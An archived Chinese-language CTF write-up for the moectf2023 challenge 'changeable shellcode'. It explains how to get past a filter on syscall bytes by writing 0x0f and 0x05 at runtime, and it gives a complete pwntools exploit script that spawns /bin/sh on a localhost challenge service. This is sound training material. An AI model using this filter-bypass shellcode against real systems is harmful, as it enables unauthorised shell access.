---
title: moectf2023 - changeable shellcode
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/24/changeable_shellcode
published_at: '2023-09-24'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:93f857cc2fcf971fad86af9f0c75e6a8c91accdf84a9aa7bf65aa0f42406f181
---

> **原文标题**：moectf2023 - changeable shellcode
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/24/changeable_shellcode>
> **发布日期**：2023-09-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`shellcode`, 保护全开
ghidra分析为64位程序

## 解题思路

有40个字节的空间，并且没有syscall，需要实现打开shell

而存放的地方，更是~~十分甚至是九分的~~奇怪，这个值在rax寄存器中有
gdb `vmmap`查看发现该区域可读写执行

总体思路就是在这片区域分别连续写入0x5和0xf来绕开检测，
然后跳转到写了syscall`|05|0f|`的地址，
并且除了syscall以外的指令要写到最简以免长度超限

tips

1. 32位的int 0x80好像不能用，就算设置rax=0xb，也无法正常打开shell
2. 不要用ascii转换器，22字节的shellcode可以转出76字节来

## EXPLOIT

```iseeu
from pwn import *
sh = remote("localhost", 43877)

code = '''
mov rbx, 0x68732f6e69622f   ; '/bin/sh'
push rbx
mov rdi, rsp                ; rsp现在指向栈上sh字符串位置
xor esi, esi                ; 如果push rsp再用ni会直接运行到底，建议使用si
xor edx, edx
mov qword ptr[rax], 0xf     ; rax -> 0x114514000
nop                         ; preventing optimization
mov qword ptr[rax + 1], 0x5
push 0x3b
pop rax
jmp $ - 0x25                ; 64位的跳转偏移地址是这样的！跳转回0x114514000
'''
# 汇编后39字节，还可以压得更小的也可以开一个discussion

shc = asm(code, arch='amd64')
sh.sendline(shc)
sh.interactive()
```

Done.
